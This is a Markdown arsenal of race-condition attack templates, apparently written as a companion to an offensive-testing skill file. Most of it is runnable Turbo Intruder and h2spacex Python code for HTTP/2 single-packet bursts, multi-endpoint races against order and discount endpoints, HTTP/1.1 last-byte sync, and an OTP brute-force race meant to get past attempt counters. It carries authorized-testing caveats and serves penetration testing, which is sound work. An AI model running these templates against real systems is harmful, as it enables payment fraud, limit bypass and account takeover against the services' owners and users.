# Race Condition Template Arsenal — `godmode-race-condition`

Copy-paste Turbo Intruder and h2spacex templates for every synchronization primitive. **Authorized testing only.** Keep bursts small, target reversible state, confirm the **side effect** (not just two 200s), and clean up. `SKILL.md` carries the curated subset and methodology.

> Load the exact request into Turbo Intruder (right-click → *Extensions → Turbo Intruder → Send to Turbo Intruder*), fix any session/CSRF token so every queued request is valid, then paste a template below.

---

## 1. Single-packet attack (HTTP/2) — the default

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2)        # HTTP/2 single-packet
    for i in range(30):
        engine.queue(target.req, gate='race1')          # last frame of each stream withheld
    engine.openGate('race1')                            # release all at once -> ~1 ms spread

def handleResponse(req, interesting):
    table.add(req)                                       # inspect status/length/body for over-limit success
```

Success criterion: 2+ success responses where only one should occur, a negative balance, or a duplicate "unique" row.

---

## 2. Ping-frame refinement (2024, Kettle) — servers that process early

Some servers begin processing a request before its last frame arrives, so a naive single-packet burst spreads out. Delay the final frames slightly and send an HTTP/2 PING first so the connection is primed and every last byte lands together. Reported >200% accuracy gain on nginx; shrinks exploitable windows to ~200 µs.

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2)
    # warm + prime: send a throwaway request first so TCP/TLS/HTTP2 state is hot
    engine.queue(target.req, gate='warm')
    engine.openGate('warm')
    for i in range(30):
        engine.queue(target.req, gate='race1')
    engine.openGate('race1')

def handleResponse(req, interesting):
    table.add(req)
```

For true PING-frame control (delay then PING then release) use **h2spacex** (section 7), which exposes the frame scheduling Turbo Intruder abstracts away.

---

## 3. Connection warming (reduce first-request skew)

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2)
    # a couple of innocuous warm-up requests on the same connection
    for _ in range(3):
        engine.queue(target.req, gate='warm')
    engine.openGate('warm')
    for i in range(30):
        engine.queue(target.req, gate='attack')
    engine.openGate('attack')

def handleResponse(req, interesting):
    table.add(req)
```

Use when the first request in a burst is consistently slower (cold caches, lazy init) and skews the window.

---

## 4. Multi-endpoint race (two different requests, one window)

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2)
    confirmOrder  = '''POST /order/confirm HTTP/2\r\nHost: TARGET\r\n...\r\n\r\n'''
    applyDiscount = '''POST /order/discount HTTP/2\r\nHost: TARGET\r\n...\r\n\r\n'''
    engine.queue(confirmOrder,  gate='r')
    engine.queue(applyDiscount, gate='r')
    engine.openGate('r')      # both land in the same window -> interleave server-side

def handleResponse(req, interesting):
    table.add(req)
```

Classic outcomes: item added to a paid order after totalling (free item); discount applied to an already-confirmed order; add-funds while withdrawing.

---

## 5. OTP / rate-limit overrun (wordlist of guesses)

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2)
    # target.req contains %s where the OTP goes; wordlist = 0000..9999 (only if in scope)
    for guess in wordlists.clipboard:
        engine.queue(target.req, guess, gate='otp')
    engine.openGate('otp')    # all read the same low attempt-counter before any increment commits

def handleResponse(req, interesting):
    if '200' in req.status or 'success' in req.response:
        table.add(req)
```

Only against a small candidate set, and only where explicitly authorized. The window — not brute-force volume — is the point; keep the set minimal.

---

## 6. Last-byte synchronization (HTTP/1.1 fallback)

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=30,
                           engine=Engine.THREADED,
                           pipeline=False)
    for i in range(30):
        engine.queue(target.req, gate='race1')   # all but final byte pre-sent
    engine.openGate('race1')                      # release final bytes together

def handleResponse(req, interesting):
    table.add(req)
```

Use when the target has no HTTP/2. More jitter than single-packet; re-run several times — success is probabilistic.

---

## 7. h2spacex (Python, low-level HTTP/2 frame control)

```python
# pip install h2spacex ; exposes frame-level timing (true ping-frame single-packet)
from h2spacex import H2OnTlsConnection
from h2spacex import h2_frames

conn = H2OnTlsConnection(hostname='TARGET', port_number=443)
conn.setup_connection()
sid = conn.generate_stream_ids(number_of_streams=30)
frames = []
for i in sid:
    header_frames, data_frame = conn.create_single_packet_http2_post_request_frames(
        method='POST', path='/coupon/redeem', stream_id=i,
        headers_string='content-type: application/json', body='{"code":"TEST"}')
    frames.append(header_frames)
# send all headers + all-but-last data, then release last frames together (optionally after a PING)
conn.send_frames_sequence(frames)
conn.send_ping_frame()
# ... release withheld frames
```

Use h2spacex when you need explicit PING-frame timing, HTTP/2-specific edge cases, or scripting outside Burp.

---

## 8. First-sequence-sync (beyond the single-packet cap)

For races needing thousands of parallel requests or requests too large for one packet, RyotaK/GMO Flatt's first-sequence-sync uses IP fragmentation + TCP sequence reordering to land ~10,000 requests in ~166 ms. It is TCP/IP-layer work, not a Turbo Intruder template — use the published PoC tooling from the GMO Flatt research and confirm the technique is in scope (it is noisier at the network layer).

---

## 9. HTTP/3 (QUIC) races — QuicDraw

Where the edge is HTTP/3-only (no HTTP/2 to downgrade to), last-byte sync has been adapted to QUIC in CyberArk's open-source QuicDraw. Confirm the protocol first and use the tool's current release; treat it as experimental and verify in a lab before a live engagement.

---

## Success-criteria checklist (every template)

```text
[ ] 2+ "success" where only one should occur   OR
[ ] a counter/balance that went negative / past its limit   OR
[ ] a duplicate "unique" value (same email/username/order)
[ ] confirmed the SIDE EFFECT persisted (not just two HTTP 200s / idempotent retry)
[ ] recorded: request, parallel count, sync method; cleaned up created state
```
